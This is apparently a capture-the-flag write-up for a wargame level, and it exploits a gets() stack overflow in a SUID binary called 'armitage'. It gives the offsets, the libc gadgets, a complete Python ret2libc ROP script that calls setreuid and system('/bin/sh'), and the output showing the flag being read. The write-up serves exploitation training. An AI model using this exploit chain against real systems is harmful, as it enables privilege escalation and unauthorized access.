# RainFall level03 — `armitage` (ret2libc ROP)

- **Goal**: As `level03`, obtain the password in `/home/flag03/.pass` (uid 1020).
- **Flag**: `8c33zqo7hytqnsx9h3nb4juf3rdjbd80`
- **Vulnerability**: `gets(msg)` in `queue_job` — stack overflow of `char msg[128]` (offset 136).
- **Technique**: ret2libc ROP (`setreuid(1020,1020)` → `system("/bin/sh")`).

---

## 1. Protections & Environment

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | None | Direct return-address overwrite |
| NX | Enabled | No shellcode → ret2libc |
| PIE | None | Binary addresses fixed |
| ASLR | Disabled | libc base fixed |
| CET (SHSTK/IBT) | Binary supports it | **Not enforced if the CPU lacks support** |

```bash
cat /proc/sys/kernel/randomize_va_space    # 0 -> ASLR off
grep -o 'shstk\|ibt\|cet' /proc/cpuinfo     # (empty) -> CET not enforced -> ret2libc OK
gdb -batch -ex 'break main' -ex run -ex 'info proc mappings' ./armitage | grep libc
#   0x7ffff7c00000 ... libc.so.6   -> LIBC_BASE confirmed
id flag03                                   # uid=1020 -> TARGET_UID
```

> **Lesson**: `checksec`'s CET line means "the binary is CET-ready," not that it is enforced. Cross-check CPU support via `/proc/cpuinfo`.

---

## 2. Vulnerability & Offset

```c
char msg[MSG_SIZE];   // 128, the only stack local
gets(msg);            // *** no length check ***
if (!validate_job(msg)) {...}   // requires msg[0..2] == "JOB"
strncpy(job_queue[...].payload, msg+4, MSG_SIZE-1);  // bound-safe (global, irrelevant)
```

```
msg[128] + saved RBP(8) = 136   -> return address
```

**→ Offset = 136.**

**Input constraints:** `"JOB"` prefix required (`validate_job`); no `\x0a` in any ROP address (`gets`).

---

## 3. ROP Chain (ret2libc)

```
setreuid(1020, 1020)   ; raise real/effective UID to flag03
system("/bin/sh")      ; shell
```

| Symbol/gadget | Offset | Verification |
| --- | --- | --- |
| `pop rdi ; ret` | `0x10f78b` | `objdump -d` |
| `pop rsi ; ret` | dynamic search | `\x5e\xc3` pattern (address with no bad byte) |
| `system` | `0x058750` | `nm -D` |
| `setreuid` | `0x1270d0` | `nm -D` |
| `"/bin/sh"` | `0x1cb42f` | `strings -a -t x` |

> **Why search `pop rsi` dynamically**: hardcoded `0x110a7d` → `...d10a7d` → second byte `0x0a` (bad byte). Scan the `\x5e\xc3` pattern for a bad-byte-free address → `0x110bac`.
>
> **Stack alignment**: this chain satisfies `RSP%16==0` at the `system` entry **with no padding**. A carelessly added `ret` actually breaks alignment → **add alignment padding per-chain only when needed.**

---

## 4. Exploit

```python
#!/usr/bin/env python3
# gets(msg[128]) overflow, offset 136 -> ret2libc setreuid+system
import struct
LIBC_PATH = "/lib/x86_64-linux-gnu/libc.so.6"
LIBC_BASE = 0x7ffff7c00000   # gdb "info proc mappings"
BAD_BYTES = (0x0a,)          # gets() stops at '\n'
TARGET_UID = 1020

def p64(v): return struct.pack("<Q", v)
def has_bad(a): return any(b in p64(a) for b in BAD_BYTES)
def find_safe_gadget(data, pattern, base):
    i = 0
    while True:
        i = data.find(pattern, i+1)
        if i == -1: raise RuntimeError("no safe gadget")
        if not has_bad(base+i): return base+i

libc = open(LIBC_PATH, "rb").read()
POP_RDI  = LIBC_BASE + 0x10f78b
POP_RSI  = find_safe_gadget(libc, b"\x5e\xc3", LIBC_BASE)
SETREUID = LIBC_BASE + 0x1270d0
SYSTEM   = LIBC_BASE + 0x058750
BIN_SH   = LIBC_BASE + 0x1cb42f

payload  = b"JOB:" + b"A"*(128-4) + b"B"*8    # fills msg + saved rbp
payload += p64(POP_RDI) + p64(TARGET_UID)
payload += p64(POP_RSI) + p64(TARGET_UID)
payload += p64(SETREUID)
payload += p64(POP_RDI) + p64(BIN_SH)
payload += p64(SYSTEM)
import sys; sys.stdout.buffer.write(payload + b"\n")
```

```bash
# launch.sh : feed commands to the shell (prevents the pipe-EOF death)
(python3 exploit.py; echo "id; cat /home/flag03/.pass; echo '=== DONE ==='") | /home/level03/armitage
```

**Result:**
```
uid=1020(flag03) gid=1006(level03) ...
8c33zqo7hytqnsx9h3nb4juf3rdjbd80
=== DONE ===
Segmentation fault (core dumped)   <- tail after the flag. Harmless.
```

---

## 5. Likely Q&A

- **Vulnerability?** → `gets(msg[128])` BOF, offset 136.
- **Why setreuid first?** → A SUID binary may have only euid raised at runtime; raise the real UID too to guarantee a flag03 shell.
- **Bad byte?** → `gets` stops at `\x0a` → pick a `pop rsi` gadget by pattern search with no bad byte.
- **Why doesn't the shell work immediately?** → The pipe hits EOF and the shell dies without input → feed commands via `echo`.

## References
- `system(3)`: https://man7.org/linux/man-pages/man3/system.3.html
- pwntools ROP: https://docs.pwntools.com/en/stable/rop/rop.html

> **Fact-check**: libc offsets and `LIBC_BASE` are measured on this machine (ASLR off, glibc 2.39). Re-measure elsewhere with `nm -D`/`strings`/`objdump`.
